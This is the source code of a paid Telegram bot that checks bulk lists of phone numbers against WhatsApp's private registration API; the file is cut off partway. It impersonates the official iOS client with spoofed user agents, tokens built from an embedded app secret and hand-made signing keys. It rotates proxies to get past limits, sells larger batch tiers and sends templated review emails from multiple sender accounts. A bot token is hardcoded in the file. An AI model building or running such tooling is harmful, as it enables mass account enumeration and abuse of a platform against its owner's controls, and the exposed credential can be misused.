const { Telegraf, Markup } = require('telegraf');
const fs = require('fs');
const crypto = require('crypto');
const net = require('net');
const tls = require('tls');
const http = require('http');
const https = require('https');
const nodemailer = require('nodemailer');
const path = require('path');
const axios = require('axios');
const ipMonitor = require('./ip-monitor');
const XLSX = require('xlsx');
const { parse } = require('csv-parse/sync');
const PROSES_FILE = path.join(__dirname, 'proses.json');

const BOT_TOKEN = process.env.BOT_TOKEN || '9050636240:AAHnnyfTv_3VBUNV8-_CkYBFRv2rV6ONF4A';
const BOT_USERNAME = 'detektorwangsaf_bot';
const OWNER_IDS = ['8920279824', '8752248620'];
const isSuperOwner = (userId) => OWNER_IDS.includes(String(userId));
const isOwner = (userId) => {
    if (isSuperOwner(userId)) return true;
    try {
        const db = getDB();
        const admins = Array.isArray(db.config && db.config.admin_ids) ? db.config.admin_ids : [];
        return admins.map(String).includes(String(userId));
    } catch (_) { return false; }
};
const GROUP_INVITE_LINK = 'https://t.me/detekwangsaf';
const DB_FILE = './database.json';
const DATA_FILE = './data.json';
const EMAIL_SECRET_KEY_FILE = './email_app_secret.key';
const PENDING_TRX_FILE = './pending_trx.json';
const DETEK_MAX_PERCOBAAN = 3;
const DETEK_JEDA_RETRY = 0.3;
const DETEK_TIMEOUT = 15;
const DETEK_RETRY_NO_ROUTES = 3;
const DETEK_NO_ROUTES_EARLY_STOP = 1;
const VERSI = '2.26.49.74';
const WA_MARK = '0a1mLfGUIBVrMKF1RdvLI5lkRBvof6vn0fD2QRSM';
const API_URL = 'https://v.whatsapp.net/v2/code';
const BOT_DISPLAY_NAME = '𝐖𝐀𝐍𝐆𝐒𝐀𝐅 𝐃𝐄𝐓𝐄𝐊𝐓𝐎𝐑';
const refreshCooldownData = {};

const merekJelek = ['Apple-iPhone_13', 'Apple-iPhone_13_Pro', 'Apple-iPhone_14', 'Apple-iPhone_14_Pro', 'Apple-iPhone_15', 'Apple-iPhone_15_Pro', 'Apple-iPhone_12', 'Apple-iPhone_SE_3'];
const iosJelek = ['17.5.1', '17.6.1', '18.0', '18.1.1', '16.7.8'];
const KODE_NEGARA = new Set([1, 7, 20, 27, 30, 31, 32, 33, 34, 36, 39, 40, 41, 43, 44, 45, 46, 47, 48, 49, 51, 52, 53, 54, 55, 56, 57, 58, 60, 61, 62, 63, 64, 65, 66, 81, 82, 84, 86, 90, 91, 92, 93, 94, 95, 98, 211, 212, 213, 216, 218, 220, 221, 222, 223, 224, 225, 226, 227, 228, 229, 230, 231, 232, 233, 234, 235, 236, 237, 238, 239, 240, 241, 242, 243, 244, 245, 246, 248, 249, 250, 251, 252, 253, 254, 255, 256, 257, 258, 260, 261, 262, 263, 264, 265, 266, 267, 268, 269, 290, 291, 297, 298, 299, 350, 351, 352, 353, 354, 355, 356, 357, 358, 359, 370, 371, 372, 373, 374, 375, 376, 377, 378, 380, 381, 382, 383, 385, 386, 387, 389, 420, 421, 423, 500, 501, 502, 503, 504, 505, 506, 507, 508, 509, 590, 591, 592, 593, 594, 595, 596, 597, 598, 599, 670, 672, 673, 674, 675, 676, 677, 678, 679, 680, 681, 682, 683, 685, 686, 687, 688, 689, 690, 691, 692, 800, 808, 850, 852, 853, 855, 856, 870, 878, 880, 881, 882, 883, 886, 888, 960, 961, 962, 963, 964, 965, 966, 967, 968, 970, 971, 972, 973, 974, 975, 976, 977, 979, 992, 993, 994, 995, 996, 998]);
const RETRY_REASONS = new Set(['dataimpulse_gagal', 'timeout_1detik', 'tai_gagal', 'semua_ampas_gagal', 'semua_tai_gagal']);

const bot = new Telegraf(BOT_TOKEN, { handlerTimeout: 90000 });

bot.catch((err, ctx) => {
    console.error('\n========== BOT ERROR ==========');
    console.error('Update type:', ctx?.updateType);
    console.error('User ID:', ctx?.from?.id);
    console.error('Error:', err.message);
    console.error('Stack:', err.stack);
    console.error('================================\n');
});

const pendingJumlahDetek = new Map();
const normalisasiTeks = (str) => {
    let out = '';
    for (const ch of String(str || '')) {
        const code = ch.codePointAt(0);
        if (code >= 0x1D5D4 && code <= 0x1D5ED) out += String.fromCharCode(65 + code - 0x1D5D4);
        else if (code >= 0x1D5EE && code <= 0x1D607) out += String.fromCharCode(97 + code - 0x1D5EE);
        else if (code >= 0x1D7EC && code <= 0x1D7F5) out += String.fromCharCode(48 + code - 0x1D7EC);
        else out += ch;
    }
    return out;
};

const bersihkanTombol = (tombol) => {
    if (tombol && typeof tombol === 'object' && !tombol.url) {
        return { text: String(tombol.text ?? ''), callback_data: String(tombol.callback_data || 'noop') };
    }
    return tombol;
};

const apiAsli = bot.telegram.callApi.bind(bot.telegram);
bot.telegram.callApi = function(method, data = {}, ...sisanya) {
    const salin = { ...data };
    if (salin.reply_markup && Array.isArray(salin.reply_markup.inline_keyboard)) {
        salin.reply_markup = { ...salin.reply_markup, inline_keyboard: salin.reply_markup.inline_keyboard.map(baris => Array.isArray(baris) ? baris.map(bersihkanTombol) : baris) };
    }
    if (Array.isArray(salin.inline_keyboard)) {
        salin.inline_keyboard = salin.inline_keyboard.map(baris => Array.isArray(baris) ? baris.map(bersihkanTombol) : baris);
    }
    return apiAsli(method, salin, ...sisanya);
};

const modeDetekUser = {};
const lastModeUser = {};
const lastSiapUser = {};
const lastErrorUser = {};
const lastHasilDetekUser = {};
const pendingOwnerReplyMap = {};
const ownerState = {};
const tempProxyData = {};
const monitoringProxy = [];
const busyUsers = new Set();
const activeDetectionRuns = new Set();
let restartTimer = null;
const debounceMap = new Map();
const detekSesiAktif = {};
const bandingEmailState = {};

const tb = (str) => {
    const chars = {
        'a': '𝗮', 'b': '𝗯', 'c': '𝗰', 'd': '𝗱', 'e': '𝗲', 'f': '𝗳', 'g': '𝗴', 'h': '𝗵', 'i': '𝗶', 'j': '𝗷', 'k': '𝗸', 'l': '𝗹', 'm': '𝗺', 'n': '𝗻', 'o': '𝗼', 'p': '𝗽', 'q': '𝗾', 'r': '𝗿', 's': '𝘀', 't': '𝘁', 'u': '𝘂', 'v': '𝘃', 'w': '𝘄', 'x': '𝘅', 'y': '𝘆', 'z': '𝘇',
        'A': '𝗔', 'B': '𝗕', 'C': '𝗖', 'D': '𝗗', 'E': '𝗘', 'F': '𝗙', 'G': '𝗚', 'H': '𝗛', 'I': '𝗜', 'J': '𝗝', 'K': '𝗞', 'L': '𝗟', 'M': '𝗠', 'N': '𝗡', 'O': '𝗢', 'P': '𝗣', 'Q': '𝗤', 'R': '𝗥', 'S': '𝗦', 'T': '𝗧', 'U': '𝗨', 'V': '𝗩', 'W': '𝗪', 'X': '𝗫', 'Y': '𝗬', 'Z': '𝗭',
        '0': '𝟬', '1': '𝟭', '2': '𝟮', '3': '𝟯', '4': '𝟰', '5': '𝟱', '6': '𝟲', '7': '𝟳', '8': '𝟴', '9': '𝟵'
    };
    return String(str).split('').map(c => chars[c] || c).join('');
};

const HIJAU_KEYWORDS = ['acc', 'sudah bayar', 'verifikasi', 'setuju', 'siap otp', 'done', 'approve', 'terima', 'aktif'];
const MERAH_KEYWORDS = ['tolak', 'batal', 'belum', 'cancel', 'tutup', 'reject', 'hapus', 'keluar', 'gagal'];

const determineStyle = (text) => {
    const txt = String(text || '').toLowerCase();
    for (const kw of HIJAU_KEYWORDS) { if (txt.includes(kw)) return 'success'; }
    for (const kw of MERAH_KEYWORDS) { if (txt.includes(kw)) return 'danger'; }
    return 'primary';
};

const origInlineKeyboard = Markup.inlineKeyboard;
Markup.inlineKeyboard = function(buttons, options) {
    if (Array.isArray(buttons)) {
        buttons = buttons.map(row => {
            if (Array.isArray(row)) {
                return row.map(btn => {
                    if (btn && typeof btn === 'object' && !btn.url) {
                        if (!btn.style) btn.style = determineStyle(btn.text);
                    }
                    return btn;
                });
            }
            return row;
        });
    }
    return origInlineKeyboard.call(this, buttons, options);
};

const initializeFiles = () => {
    if (!fs.existsSync(DB_FILE)) {
        fs.writeFileSync(DB_FILE, JSON.stringify({
            users: {},
            stats: { total_user: 0, total_deteksi: 0, free: 0, premium: 0, super: 0, revenue: 0, trx: 0 },
            config: {
                notification_group_ids: [],
                verification_group_id: null,
                verification_group_ids: [],
                verification_links: [],
                verification_link: null,
                proxies: [],
                default_proxy_id: null,
                welcome_enabled: false,
                email_senders: [],
                email_recipients: [],
                email_app_passwords: [],
                email_sender_last_used: {},
                email_templates: [
                    { name: 'Metode 1', body: 'Yth. Tim Dukungan,\n\nSaya ingin mengajukan peninjauan untuk nomor WhatsApp {nomor}. Mohon informasikan proses resmi yang perlu saya ikuti.\n\nTerima kasih.' },
                    { name: 'Metode 2', body: 'Halo Tim Dukungan WhatsApp,\n\nMohon bantu tinjau status akun dengan nomor {nomor}. Jika diperlukan, saya bersedia memberikan informasi tambahan melalui kanal resmi.\n\nTerima kasih.' }
                ]
            }
        }, null, 2));
    }
    if (!fs.existsSync(PENDING_TRX_FILE)) fs.writeFileSync(PENDING_TRX_FILE, JSON.stringify({}, null, 2));
    if (!fs.existsSync(DATA_FILE)) fs.writeFileSync(DATA_FILE, JSON.stringify({ users: {} }, null, 2));
};
initializeFiles();

const normalisasiDataDeteksi = (data) => {
    if (!data || typeof data !== 'object' || Array.isArray(data)) data = {};
    if (!data.users || typeof data.users !== 'object' || Array.isArray(data.users)) data.users = {};
    for (const [id, item] of Object.entries(data.users)) {
        if (!item || typeof item !== 'object') data.users[id] = {};
        const user = data.users[id];
        for (const key of ['ngambek', 'error', 'timeout']) {
            if (!Array.isArray(user[key])) user[key] = [];
            user[key] = [...new Set(user[key].map(v => String(v || '').replace(/[^\d]/g, '')).filter(Boolean))].slice(-5000);
        }
        if (!['proxy', 'server'].includes(user.mode)) user.mode = 'proxy';
    }
    return data;
};
let dataDeteksi;
try { dataDeteksi = normalisasiDataDeteksi(JSON.parse(fs.readFileSync(DATA_FILE, 'utf8'))); }
catch (err) { console.error('[DATA DETEKSI] Gagal membaca data.json:', err.message); dataDeteksi = normalisasiDataDeteksi({}); }
const simpanDataDeteksi = () => {
    const temp = `${DATA_FILE}.${process.pid}.tmp`;
    try {
        fs.writeFileSync(temp, JSON.stringify(dataDeteksi, null, 2), 'utf8');
        fs.renameSync(temp, DATA_FILE);
        return true;
    } catch (err) {
        try { fs.unlinkSync(temp); } catch (_) {}
        console.error('[DATA DETEKSI] Gagal menyimpan data.json:', err.message);
        return false;
    }
};
const ambilDataDeteksiUser = (userId) => {
    const id = String(userId);
    if (!dataDeteksi.users[id]) dataDeteksi.users[id] = { ngambek: [], error: [], timeout: [], mode: 'proxy' };
    return dataDeteksi.users[id];
};
const simpanHasilAntrean = (userId, nomor, kategori, mode) => {
    const userData = ambilDataDeteksiUser(userId);
    const clean = String(nomor || '')
    .trim()
    .replace(/[^\d+]/g, '')
    .replace(/^00/, '+');

const nomorFinal = clean.startsWith('+')
    ? clean
    : '+' + clean.replace(/^0+/, '');
    if (!clean) return;
    for (const key of ['ngambek', 'error', 'timeout']) userData[key] = userData[key].filter(n => n !== clean);
    if (['ngambek', 'error', 'timeout'].includes(kategori)) {
        userData[kategori].push(clean);
        userData[kategori] = [...new Set(userData[kategori])].slice(-5000);
    }
    if (mode) userData.mode = mode === true || mode === 'proxy' ? 'proxy' : 'server';
    userData.updatedAt = new Date().toISOString();
    simpanDataDeteksi();
};
for (const [id, item] of Object.entries(dataDeteksi.users)) {
    lastErrorUser[id] = [...item.error, ...item.timeout];
}

const AUTO_RESET_DATA = setInterval(() => {
    try {

        dataDeteksi = normalisasiDataDeteksi({ users: {} });

        for (const id of Object.keys(lastErrorUser)) {
            delete lastErrorUser[id];
        }

        const berhasil = simpanDataDeteksi();

        if (!berhasil) {
            console.error('[AUTO RESET] Gagal menyimpan data.json.');
            return;
        }

        console.log('[AUTO RESET] data.json berhasil direset.');

        const db = getDB();
        const daftarAdmin = [
            ...OWNER_IDS,
            ...(Array.isArray(db.config?.admin_ids)
                ? db.config.admin_ids
                : [])
        ];

        const adminUnik = [...new Set(daftarAdmin.map(String))];

        const waktu = new Date().toLocaleString('id-ID', {
            timeZone: 'Asia/Jakarta'
        });

        const pesan =
            '🔄 <b>AUTO RESET DATA.JSON</b>\n\n' +
            '✅ File <code>data.json</code> berhasil dikosongkan.\n' +
            '⏱ Interval: 120 menit\n' +
            `📅 Waktu: ${waktu} WIB\n\n` +
            '📁 Status: Berhasil';

        for (const adminId of adminUnik) {
            bot.telegram.sendMessage(adminId, pesan, {
                parse_mode: 'HTML'
            }).catch(err => {
                console.error(
                    `[NOTIF ADMIN] Gagal mengirim ke ${adminId}:`,
                    err.message
                );
            });
        }

    } catch (err) {
        console.error('[AUTO RESET] Gagal:', err.message);
    }
}, 120 * 60 * 1000);

const normalisasiDB = (data) => {
    if (!data || typeof data !== 'object') data = {};
    if (!data.users || typeof data.users !== 'object') data.users = {};
    if (!data.stats || typeof data.stats !== 'object') data.stats = {};
    ['total_user','total_deteksi','free','premium','super','revenue','trx'].forEach(k => {
        data.stats[k] = Number(data.stats[k]) || 0;
    });
    if (!data.config || typeof data.config !== 'object') data.config = {};
    if (!Array.isArray(data.config.notification_group_ids)) data.config.notification_group_ids = [];
    if (!Array.isArray(data.config.verification_group_ids)) data.config.verification_group_ids = [];
    if (!Array.isArray(data.config.verification_links)) data.config.verification_links = [];
    if (!Array.isArray(data.config.proxies)) data.config.proxies = [];
    if (!data.config.tiers || typeof data.config.tiers !== 'object') data.config.tiers = {};
    if (!data.config.tiers.FREE) data.config.tiers.FREE = { maxBatch: 5, cooldownSeconds: 0, prices: {} };
    if (typeof data.config.freeDailyLimitEnabled !== 'boolean') data.config.freeDailyLimitEnabled = true;
    if (!Number.isInteger(Number(data.config.freeDailyLimit)) || Number(data.config.freeDailyLimit) < 0) data.config.freeDailyLimit = 5;
    if (typeof data.config.upgradeEnabled !== 'boolean') data.config.upgradeEnabled = true;
    if (!data.config.tiers.VIP) data.config.tiers.VIP = { maxBatch: 100, cooldownSeconds: 30, prices: { 1: 5000, 3: 10000, 7: 20000, 15: 35000, 30: 50000 } };
    if (!data.config.tiers.VVIP) data.config.tiers.VVIP = { maxBatch: 500, cooldownSeconds: 0, prices: { 1: 8000, 3: 15000, 7: 30000, 30: 80000 } };
    if (!Array.isArray(data.config.payment_methods)) data.config.payment_methods = [];
    if (!Array.isArray(data.config.email_senders)) data.config.email_senders = [];
    if (!Array.isArray(data.config.email_recipients)) data.config.email_recipients = [];
    if (!Array.isArray(data.config.email_app_passwords)) data.config.email_app_passwords = [];
    if (!data.config.email_sender_last_used || typeof data.config.email_sender_last_used !== 'object') data.config.email_sender_last_used = {};
    if (!Array.isArray(data.config.email_templates) || data.config.email_templates.length === 0) data.config.email_templates = [
        { name: 'Metode 1', body: 'Yth. Tim Dukungan,\n\nSaya ingin mengajukan peninjauan untuk nomor WhatsApp {nomor}. Mohon informasikan proses resmi yang perlu saya ikuti.\n\nTerima kasih.' },
        { name: 'Metode 2', body: 'Halo Tim Dukungan WhatsApp,\n\nMohon bantu tinjau status akun dengan nomor {nomor}. Jika diperlukan, saya bersedia memberikan informasi tambahan melalui kanal resmi.\n\nTerima kasih.' }
    ];
    return data;
};

let dbCache;
try {
    dbCache = normalisasiDB(JSON.parse(fs.readFileSync(DB_FILE, 'utf8')));
} catch (err) {
    console.error('[DATABASE] Gagal membaca database.json saat startup:', err.message);
    dbCache = normalisasiDB({});
}

let dbWriteQueue = Promise.resolve();
let dbWriteVersion = 0;
const getDB = () => dbCache;

const saveDB = (data) => {
    try {
        dbCache = normalisasiDB(data || dbCache);
        const snapshot = JSON.stringify(dbCache, null, 2);
        const version = ++dbWriteVersion;
        dbWriteQueue = dbWriteQueue.then(async () => {
            const tempFile = `${DB_FILE}.${process.pid}.${version}.tmp`;
            try {
                await fs.promises.writeFile(tempFile, snapshot, 'utf8');
                await fs.promises.rename(tempFile, DB_FILE);
            } catch (err) {
                try { await fs.promises.unlink(tempFile); } catch (_) {}
                console.error('[DATABASE] Gagal menyimpan database:', err.message);
            }
        }).catch(err => {
            console.error('[DATABASE] Antrean penyimpanan bermasalah:', err.message);
        });
        return true;
    } catch (err) {
        console.error('[DATABASE] Gagal menyiapkan penyimpanan:', err.message);
        return false;
    }
};

function bacaProses() {
    try {
        if (!fs.existsSync(PROSES_FILE)) {
            fs.writeFileSync(PROSES_FILE, '{}');
        }

        return JSON.parse(fs.readFileSync(PROSES_FILE, 'utf8'));
    } catch (error) {
        console.error('[PROSES] Gagal membaca:', error);
        return {};
    }
}

function simpanProses(data) {
    const tempFile = PROSES_FILE + '.tmp';

    fs.writeFileSync(
        tempFile,
        JSON.stringify(data, null, 2)
    );

    fs.renameSync(tempFile, PROSES_FILE);
}

function normalisasiNomor(value) {
    if (value === null || value === undefined) return null;

    let nomor = String(value).trim();

    nomor = nomor.replace(/\D/g, '');

    if (!nomor) return null;

    if (nomor.startsWith('00')) {
        nomor = nomor.slice(2);
    }

    if (nomor.startsWith('0')) {
        nomor = '62' + nomor.slice(1);
    } else if (nomor.startsWith('8')) {
        nomor = '62' + nomor;
    }

    if (nomor.length < 8 || nomor.length > 15) {
        return null;
    }

    return '+' + nomor;
}

function ekstrakNomorFile(buffer, extension) {
    let rows = [];
    let hasil = [];

    function ambilNomor(value) {
        if (value === null || value === undefined) return null;

        let text = String(value).trim();

        if (!text) return null;

        const matches = text.match(/\+?\d[\d\s().-]{6,}\d/g);

        if (!matches) {

            if (!/^\+?\d[\d\s().-]*\d$/.test(text)) {
                return null;
            }
        }

        const kandidat = matches || [text];
        const nomorValid = [];

        for (let nomor of kandidat) {
            let digits = nomor.replace(/\D/g, '');

            if (digits.length < 10 || digits.length > 15) continue;

            nomorValid.push('+' + digits);
        }

        return nomorValid;
    }

    if (extension === '.txt') {
        const content = buffer.toString('utf8');

        const matches = content.match(
            /\+?\d[\d\s().-]{6,}\d/g
        ) || [];

        for (const value of matches) {
            const nomor = ambilNomor(value);
            if (nomor) hasil.push(...nomor);
        }
    }

    else if (extension === '.csv') {
        rows = parse(buffer, {
            bom: true,
            skip_empty_lines: true,
            relax_column_count: true
        });
    }

    else if (extension === '.xlsx') {
        const workbook = XLSX.read(buffer, {
            type: 'buffer',
            raw: false
        });

        const sheet = workbook.Sheets[
            workbook.SheetNames[0]
        ];

        rows = XLSX.utils.sheet_to_json(sheet, {
            header: 1,
            defval: '',
            raw: false
        });
    }

    else {
        throw new Error('Format file tidak didukung.');
    }

    if (extension === '.csv' || extension === '.xlsx') {
        for (const row of rows) {
            for (const value of row) {
                const nomor = ambilNomor(value);

                if (nomor) {
                    hasil.push(...nomor);
                }
            }
        }
    }

    return [...new Set(hasil)];
}

async function kirimNotifGrup(pesan) {
    const db = getDB();

    const grup = [
        ...new Set(
            (db.config.notification_group_ids || [])
                .map(String)
                .filter(Boolean)
        )
    ];

    if (!grup.length) {
        console.log('[NOTIF GRUP] ID grup belum diatur.');
        return;
    }

    for (const chatId of grup) {
        try {
            const hasil = await bot.telegram.callApi('sendRichMessage', {
                chat_id: chatId,
                rich_message: {
                    html: pesan
                }
            });

            console.log(
                `[NOTIF GRUP] Rich Message berhasil dikirim ke ${chatId}`
            );

        } catch (err) {
            console.error(
                `[NOTIF GRUP] Gagal ke ${chatId}:`,
                err.response?.description || err.message || err
            );
        }
    }
}

function getEmailEncryptionKey() {
    if (!fs.existsSync(EMAIL_SECRET_KEY_FILE)) {
        const key = crypto.randomBytes(32);
        fs.writeFileSync(EMAIL_SECRET_KEY_FILE, key, { mode: 0o600, flag: 'wx' });
        try { fs.chmodSync(EMAIL_SECRET_KEY_FILE, 0o600); } catch (_) {}
    }
    const key = fs.readFileSync(EMAIL_SECRET_KEY_FILE);
    if (key.length !== 32) throw new Error('Kunci enkripsi email tidak valid.');
    return key;
}
function enkripsiAppPassword(password) {
    const iv = crypto.randomBytes(12);
    const cipher = crypto.createCipheriv('aes-256-gcm', getEmailEncryptionKey(), iv);
    const encrypted = Buffer.concat([cipher.update(String(password), 'utf8'), cipher.final()]);
    return { encrypted: encrypted.toString('base64'), iv: iv.toString('base64'), authTag: cipher.getAuthTag().toString('base64') };
}
function dekripsiAppPassword(record) {
    const decipher = crypto.createDecipheriv('aes-256-gcm', getEmailEncryptionKey(), Buffer.from(record.iv, 'base64'));
    decipher.setAuthTag(Buffer.from(record.authTag, 'base64'));
    return Buffer.concat([decipher.update(Buffer.from(record.encrypted, 'base64')), decipher.final()]).toString('utf8');
}

const getPending = () => { try { return JSON.parse(fs.readFileSync(PENDING_TRX_FILE, 'utf8')); } catch (e) { return {}; } };
const savePending = (data) => { try { fs.writeFileSync(PENDING_TRX_FILE, JSON.stringify(data, null, 2)); } catch (e) {} };

const formatWaktu = () => {
    const d = new Date();
    const bln = ["Jan", "Feb", "Mar", "Apr", "Mei", "Jun", "Jul", "Ags", "Sep", "Okt", "Nov", "Des"];
    return `${d.getDate().toString().padStart(2, '0')} ${bln[d.getMonth()]} ${d.getFullYear()} | ${d.getHours().toString().padStart(2, '0')}:${d.getMinutes().toString().padStart(2, '0')}`;
};

const jeda = ms => new Promise(r => setTimeout(r, ms));

const generateBar = (current, total) => {
    const slots = 14;

    const safeTotal = Math.max(Number(total) || 0, 0);
    const safeCurrent = Math.max(Number(current) || 0, 0);

    const percent = safeTotal > 0
        ? Math.min(Math.round((safeCurrent / safeTotal) * 100), 100)
        : 0;

    const filled = Math.round((percent / 100) * slots);

    const bar = Array.from({ length: slots }, (_, i) =>
        i < filled ? '▰' : '▱'
    ).join('');

    return `
<h3>⚡ PROGRESS DETEKSI</h3>

<table bordered striped>
<tr>
    <th>Progress</th>
    <th>Persentase</th>
</tr>
<tr>
    <td><code>${bar}</code></td>
    <td><b>${percent}%</b></td>
</tr>
<tr>
    <td>Total Nomor</td>
    <td>${safeCurrent}/${safeTotal}</td>
</tr>
</table>`;
};

const getRandomProxy = () => {
    const db = getDB(); const proxies = db.config.proxies || [];
    if (proxies.length === 0) return null;
    if (db.config.default_proxy_id) {
        const defProxy = proxies.find(p => p.id === db.config.default_proxy_id);
        if (defProxy) return `http://${defProxy.user}:${defProxy.pass}@${defProxy.host}:${defProxy.port}`;
    }
    const activeProxies = proxies.filter(p => p.status !== 'offline');
    if (activeProxies.length === 0) return null;
    const p = activeProxies[Math.floor(Math.random() * activeProxies.length)];
    return `http://${p.user}:${p.pass}@${p.host}:${p.port}`;
};

function md5hex(s) { return crypto.createHash('md5').update(s, 'utf8').digest('hex'); }
function b64url(b) { return Buffer.from(b).toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, ''); }
function buatUA() { return 'WhatsApp/' + VERSI + ' iOS/' + iosJelek[Math.floor(Math.random() * iosJelek.length)] + ' Device/' + merekJelek[Math.floor(Math.random() * merekJelek.length)]; }

function toBytesLE(n, len) {
    const o = Buffer.alloc(len); let v = n;
    for (let i = 0; i < len; i++) { o[i] = Number(v & 255n); v >>= 8n; }
    return o;
}

function fromBytesLE(b) {
    let v = 0n;
    for (let i = b.length - 1; i >= 0; i--) v = (v << 8n) | BigInt(b[i]);
    return v;
}

function modPow(b, e, m) {
    let r = 1n; b %= m;
    while (e > 0n) { if (e & 1n) r = (r * b) % m; b = (b * b) % m; e >>= 1n; }
    return r;
}

const P = (1n << 255n) - 19n;
const L = (1n << 252n) + 27742317777372353535851937790883648493n;
const D = (-121665n * modPow(121666n, P - 2n, P)) % P;
const BX = 0x216936D3CD6E53FEC0A4E231FDD6DC5C692CC7609525A7B2C9562D608F25D51An;
const BY = (4n * modPow(5n, P - 2n, P)) % P;

function clampSK(sk) { const out = Buffer.from(sk); out[0] &= 248; out[31] &= 127; out[31] |= 64; return out; }

function perkalian(k, u) {
    let kInt = fromBytesLE(k); kInt &= ~7n; kInt &= ~(128n << 248n); kInt |= 64n << 248n;
    let x1 = fromBytesLE(u) & ((1n << 255n) - 1n); x1 %= P;
    let x2 = 1n, z2 = 0n, x3 = x1, z3 = 1n, swap = 0;
    for (let t = 254; t >= 0; t--) {
        const kT = Number((kInt >> BigInt(t)) & 1n); swap ^= kT;
        if (swap) { [x2, x3] = [x3, x2]; [z2, z3] = [z3, z2]; }
        swap = kT;
        const a = (x2 + z2) % P, aa = a * a % P, b = (x2 - z2 + P) % P, bb = b * b % P;
        const e = (aa - bb + P) % P, c = (x3 + z3) % P, d = (x3 - z3 + P) % P;
        const da = d * a % P, cb = c * b % P;
        x3 = (da + cb) % P; x3 = x3 * x3 % P;
        z3 = (da - cb + P) % P; z3 = z3 * z3 % P * x1 % P;
        x2 = aa * bb % P; z2 = e * ((aa + 121665n * e) % P) % P;
    }
    if (swap) { [x2, x3] = [x3, x2]; [z2, z3] = [z3, z2]; }
    return toBytesLE(x2 * modPow(z2, P - 2n, P) % P, 32);
}

function mP(v) { return ((v % P) + P) % P; }

function edAdd(p, q) {
    const [x1, y1, z1, t1] = p, [x2, y2, z2, t2] = q;
    const a = mP(mP(y1 - x1) * mP(y2 - x2)), b = mP(mP(x1 + y1) * mP(x2 + y2));
    const c = mP(2n * mP(t1 * t2) * D), d = mP(2n * mP(z1 * z2));
    const e = mP(b - a), f = mP(d - c), g = mP(d + c), h = mP(b + a);
    return [mP(e * f), mP(g * h), mP(f * g), mP(e * h)];
}

const ED_IDENTITAS = [0n, 1n, 1n, 0n], ED_BASE = [BX, BY, 1n, BX * BY % P];

function edScalar(s) {
    let p = ED_IDENTITAS;
    for (let i = 255; i >= 0; i--) { p = edAdd(p, p); if ((s >> BigInt(i)) & 1n) p = edAdd(p, ED_BASE); }
    return p;
}

function edToBytes(p) {
    const [x, y, z] = p, zi = modPow(mP(z), P - 2n, P), xn = mP(x * zi), yn = mP(y * zi);
    const r = Buffer.from(toBytesLE(yn, 32)); r[31] ^= Number(xn & 1n) << 7; return r;
}

function buatKeyPairDari(seed) {
    if (seed.length !== 32) throw new Error('seed length invalid');
    const sk = clampSK(seed), pk = Buffer.from(perkalian(sk, Buffer.concat([Buffer.from([9]), Buffer.alloc(31)])));
    pk[31] &= 127; return { public: pk, private: Buffer.from(sk) };
}

function buatKeyPair() { return buatKeyPairDari(crypto.randomBytes(32)); }

function sigma(privateKey, msg) {
    if (privateKey.length !== 32) throw new Error('pk length invalid');
    const sk = clampSK(privateKey), a = fromBytesLE(sk), aPub = edToBytes(edScalar(a));
    const sigmaBit = aPub[31] & 0x80;
    const rInt = fromBytesLE(crypto.createHash('sha512').update(Buffer.concat([sk, msg])).digest()) % L;
    const rr = edToBytes(edScalar(rInt));
    const hInt = fromBytesLE(crypto.createHash('sha512').update(Buffer.concat([rr, aPub, msg])).digest()) % L;
    const sInt = (rInt + hInt * a) % L, sig = Buffer.concat([rr, toBytesLE(sInt, 32)]);
    sig[63] |= sigmaBit; return sig;
}

function pubKeyDenganPrefix(p) { return p.length === 33 ? p : Buffer.concat([Buffer.from([5]), p]); }
function preKeyIbu(idk) { const preKey = buatKeyPair(); return { key_pair: preKey, signature: sigma(idk.private, pubKeyDenganPrefix(preKey.public)) }; }
function buatToken(nomor) { return md5hex(WA_MARK + md5hex(VERSI) + nomor); }

function pisahNomor(raw) {
    const digits = String(raw).replace(/\D/g, '');
    for (const panjang of [3, 2, 1]) {
        if (digits.length > panjang) {
            const cc = digits.slice(0, panjang);
            if (KODE_NEGARA.has(Number.parseInt(cc, 10))) return { cc, nomor: digits.slice(panjang) };
        }
    }
    return { cc: digits.slice(0, 3), nomor: digits.slice(3) };
}

const ISO_NEGARA_BY_KODE = {
    '1':'US/CA','7':'RU/KZ','20':'EG','27':'ZA','30':'GR','31':'NL','32':'BE',
    '33':'FR','34':'ES','36':'HU','39':'IT','40':'RO','41':'CH','43':'AT',
    '44':'GB','45':'DK','46':'SE','47':'NO','48':'PL','49':'DE','51':'PE',
    '52':'MX','53':'CU','54':'AR','55':'BR','56':'CL','57':'CO','58':'VE',
    '60':'MY','61':'AU','62':'ID','63':'PH','64':'NZ','65':'SG','66':'TH',
    '81':'JP','82':'KR','84':'VN','86':'CN','90':'TR','91':'IN','92':'PK',
    '93':'AF','94':'LK','95':'MM','98':'IR','211':'SS','212':'MA','213':'DZ',
    '216':'TN','218':'LY','220':'GM','221':'SN','222':'MR','223':'ML','224':'GN',
    '225':'CI','226':'BF','227':'NE','228':'TG','229':'BJ','230':'MU','231':'LR',
    '232':'SL','233':'GH','234':'NG','593':'EC','235':'TD','236':'CF','237':'CM','238':'CV',
    '239':'ST','240':'GQ','241':'GA','242':'CG','243':'CD','244':'AO','248':'SC',
    '249':'SD','250':'RW','595':'PY','591':'BO','251':'ET','252':'SO','253':'DJ','254':'KE','255':'TZ',
    '256':'UG','257':'BI','258':'MZ','260':'ZM','261':'MG','263':'ZW','264':'NA',
    '265':'MW','266':'LS','267':'BW','268':'SZ','351':'PT','352':'LU','353':'IE',
    '354':'IS','355':'AL','356':'MT','357':'CY','358':'FI','359':'BG','370':'LT',
    '371':'LV','372':'EE','373':'MD','374':'AM','375':'BY','376':'AD','380':'UA',
    '381':'RS','385':'HR','386':'SI','420':'CZ','421':'SK','852':'HK','853':'MO',
    '855':'KH','856':'LA','880':'BD','886':'TW','960':'MV','961':'LB','962':'JO',
    '963':'SY','964':'IQ','965':'KW','966':'SA','967':'YE','968':'OM','971':'AE',
    '972':'IL','973':'BH','974':'QA','975':'BT','976':'MN','977':'NP','992':'TJ',
    '993':'TM','994':'AZ','995':'GE','996':'KG','998':'UZ'
};

function kodeNegaraISO(nomor) {
    const { cc } = pisahNomor(nomor);
    return ISO_NEGARA_BY_KODE[cc] || (cc ? `+${cc}` : 'Tidak diketahui');
}

function benderaNegara(kode) {
    const flags = {
        'US/CA': '🇺🇸/🇨🇦',
        'RU/KZ': '🇷🇺/🇰🇿'
    };
    if (flags[kode]) return flags[kode];
    if (typeof kode !== 'string' || !/^[A-Z]{2}$/.test(kode)) return '🏳️';
